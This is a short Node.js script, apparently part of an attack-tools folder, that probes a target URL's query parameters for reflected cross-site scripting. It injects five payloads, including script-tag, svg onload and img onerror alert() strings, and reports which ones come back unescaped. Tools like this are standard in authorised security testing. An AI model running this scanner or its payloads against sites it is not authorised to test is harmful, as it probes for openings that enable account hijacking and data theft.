#!/usr/bin/env node
import { installWebAuth } from "./_web_auth.mjs";
installWebAuth();
// web_xss_scan.mjs — 参数反射型 XSS 快速探测（唯一 marker 判定）
// 用法: node tools/attacks/web_xss_scan.mjs "http://target/s?q=1" [--param q] [--json]
const UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36";

function parseArgs(argv) {
  const o = { url: "", param: "", json: false, timeoutMs: 12000 };
  const a = argv.slice(2);
  for (let i = 0; i < a.length; i += 1) {
    const t = a[i];
    if (t === "--param") o.param = a[++i] || "";
    else if (t === "--json") o.json = true;
    else if (t === "--timeout") o.timeoutMs = Number(a[++i]) || 12000;
    else if (!t.startsWith("--") && !o.url) o.url = t;
  }
  return o;
}
const args = parseArgs(process.argv);
if (!args.url) {
  console.error("用法: node tools/attacks/web_xss_scan.mjs <url-with-query> [--param name] [--json]");
  process.exit(2);
}

let base;
try { base = new URL(args.url); } catch { console.error("invalid url"); process.exit(2); }
const params = args.param ? [args.param] : [...base.searchParams.keys()];
if (params.length === 0) params.push("q");

async function fetchText(url) {
  const ctl = new AbortController();
  const timer = setTimeout(() => ctl.abort(), args.timeoutMs);
  try {
    const res = await fetch(url, { headers: { "user-agent": UA }, redirect: "manual", signal: ctl.signal });
    const text = await res.text();
    return { ok: true, status: res.status, text };
  } catch (e) {
    return { ok: false, status: 0, text: "", error: String((e && e.message) || e) };
  } finally {
    clearTimeout(timer);
  }
}

const payloads = [
  (id) => `<xss${id}>`,
  (id) => `"><svg onload=alert(${id})>`,
  (id) => `<script>alert(${id})</script>`,
  (id) => `';alert(${id})//`,
  (id) => `<img src=x onerror=alert(${id})>`,
];

const findings = [];
const details = [];
let n = 0;
for (const p of params) {
  for (const gen of payloads) {
    n += 1;
    const mark = "xss" + n;
    const payload = gen(mark);
    const u = new URL(base.toString());
    u.searchParams.set(p, payload);
    const r = await fetchText(u.toString());
    const reflected = r.ok && r.text.includes(payload);
    // 未转义或仅部分转义：同时检测 marker 是否出现在响应中
    const markerOnly = r.ok && r.text.includes(mark) && !reflected;
    details.push({ param: p, payload, status: r.status, reflected, markerOnly });
    if (reflected) {
      findings.push({ param: p, payload, status: r.status, kind: "reflected-raw" });
      if (!args.json) console.log(`XSS-FOUND param=${p} status=${r.status} payload=${payload}`);
    } else if (markerOnly && gen === payloads[0]) {
      if (!args.json) console.log(`[i] param=${p} marker reflected (may be encoded): ${mark}`);
    }
  }
}
const report = { target: args.url, params, tested: n, verdict: findings.length ? "xss-reflected" : "no-finding", findings, details };
if (args.json) console.log(JSON.stringify(report, null, 2));
else console.log(`XSS-SCAN-DONE tested=${n} findings=${findings.length}`);
process.exit(findings.length ? 0 : 1);
